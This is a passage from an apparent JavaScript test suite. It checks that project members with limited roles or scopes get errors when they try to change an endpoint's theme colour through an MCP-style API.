    const scopedPmMemberTok = await mkMemberToken('m-pm-req', 'pm', 'requirement');
    const devMemberTok = await mkMemberToken('m-dev-full', 'fullstack', 'project');

    assert.equal(
      (await mcp('update_endpoint_theme', { projectId, endpoint: 'ops', brandColor: '#111827' }, { authorization: `Bearer ${fullPmMemberTok}` })).error,
      true
    );
    assert.equal(
      (await mcp('update_endpoint_theme', { projectId, endpoint: 'ops', brandColor: '#333333' }, { authorization: `Bearer ${scopedPmMemberTok}` })).error,
      true
    );
    assert.equal(
      (await mcp('update_endpoint_theme', { projectId, endpoint: 'ops', brandColor: '#333333' }, { authorization: `Bearer ${devMemberTok}` })).error,
      true
    );
  });
});
